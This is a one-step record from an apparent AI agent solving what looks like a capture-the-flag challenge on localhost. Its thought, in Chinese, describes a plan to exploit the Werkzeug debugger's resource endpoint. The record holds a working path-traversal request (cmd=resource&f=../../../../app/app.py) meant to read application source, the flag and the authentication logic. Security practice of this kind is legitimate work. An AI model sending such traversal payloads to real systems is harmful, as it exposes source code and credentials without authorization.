# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 利用Werkzeug debugger的resource端点路径遍历读取app.py源码

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 若路径遍历成功则返回完整源码含flag和认证逻辑","directly_call_identifier":"werkzeug_debugger_read_app_py","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"GET","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:5003/?__debugger__=yes\u0026cmd=resource\u0026f=../../../../app/app.py"},"human_readable_thought":"利用Werkzeug debugger的resource端点路径遍历读取app.py源码","identifier":"debugger_path_traversal_read_source"}
```

